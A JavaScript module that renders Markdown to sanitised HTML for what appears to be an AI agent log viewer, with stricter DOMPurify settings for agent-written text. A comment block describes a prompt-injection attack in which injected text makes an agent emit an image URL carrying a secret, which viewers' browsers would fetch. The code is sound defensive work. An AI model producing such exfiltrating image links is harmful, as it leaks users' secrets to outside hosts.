/* Markdown to HTML through marked and DOMPurify, which _head.html loads from the CDN.

   Exports: renderMarkdown, renderMarkdownInline */

var _markedConfigured = false;
function _ensureMarked() {
  if (_markedConfigured) return;
  if (!window.marked) return;
  _markedConfigured = true;
  marked.use({
    gfm: true,
    breaks: true,
    renderer: {
      heading: function(token) {
        var text = this.parser.parseInline(token.tokens);
        var tag = 'h' + token.depth;
        var cls = token.depth === 1 ? 'text-xl font-bold mt-6 mb-3 text-gray-100'
                : token.depth === 2 ? 'text-lg font-semibold mt-6 mb-3 text-gray-100 border-b border-gray-700/50 pb-2'
                : 'text-base font-semibold mt-4 mb-2 text-gray-200';
        return '<' + tag + ' class="' + cls + '">' + text + '</' + tag + '>';
      },
    },
  });
}

// Markdown an agent (an LLM) wrote is untrusted beyond script execution: prompt-injected text can ask for an image
// whose URL carries a secret (![x](https://host/?d=...)), which every viewer's browser would fetch the moment the log
// is drawn. So nothing that loads on render survives it: an image, markdown or raw HTML, becomes a link to its URL
// labelled with its alt text, and DOMPurify drops every other fetching tag and attribute. Its links open a new tab
// with no opener and no referrer, so a click never navigates away from a live stream.
var _UNTRUSTED_MD_PURIFY = {
  USE_PROFILES: { html: true },
  FORBID_TAGS: ['img', 'picture', 'source', 'video', 'audio', 'track', 'input', 'iframe', 'frame', 'object',
    'embed', 'link', 'style', 'meta', 'base'],
  FORBID_ATTR: ['src', 'srcset', 'poster', 'background', 'style'],
};

function _untrustedImageAsLink(tag) {
  function attr(name) {
    var m = new RegExp('\\s' + name + '\\s*=\\s*(?:"([^"]*)"|\'([^\']*)\'|([^\\s>]+))', 'i').exec(tag);
    if (!m) return '';
    return m[1] !== undefined ? m[1] : (m[2] !== undefined ? m[2] : m[3]);
  }
  var src = attr('src');
  var alt = attr('alt');
  return src ? '<a href="' + src + '">' + (alt || src) + '</a>' : alt;
}

function _untrustedLinkTarget(node) {
  if (node.tagName === 'A' && node.hasAttribute('href')) {
    node.setAttribute('target', '_blank');
    node.setAttribute('rel', 'noopener noreferrer');
  }
}

// marked passes raw HTML through, so every call to it goes through these two helpers:
// its output reaches innerHTML only after DOMPurify, or as escaped text if either
// library failed to load. options.untrusted marks text an agent wrote (see _UNTRUSTED_MD_PURIFY).
function renderMarkdown(text, options) {
  _ensureMarked();
  if (!window.marked) return escapeHtml(text || '');
  var html = marked.parse(text || '');
  if (!window.DOMPurify) return escapeHtml(text || '');
  if (!(options && options.untrusted)) return DOMPurify.sanitize(html);
  html = html.replace(/<img\b[^>]*>/gi, _untrustedImageAsLink);
  var hooked = typeof DOMPurify.addHook === 'function';
  if (hooked) DOMPurify.addHook('afterSanitizeAttributes', _untrustedLinkTarget);
  try {
    return DOMPurify.sanitize(html, _UNTRUSTED_MD_PURIFY);
  } finally {
    if (hooked) DOMPurify.removeHook('afterSanitizeAttributes', _untrustedLinkTarget);
  }
}

function renderMarkdownInline(text) {
  _ensureMarked();
  if (!window.marked) return escapeHtml(text || '');
  var html = marked.parseInline(text || '');
  return window.DOMPurify ? DOMPurify.sanitize(html) : escapeHtml(text || '');
}
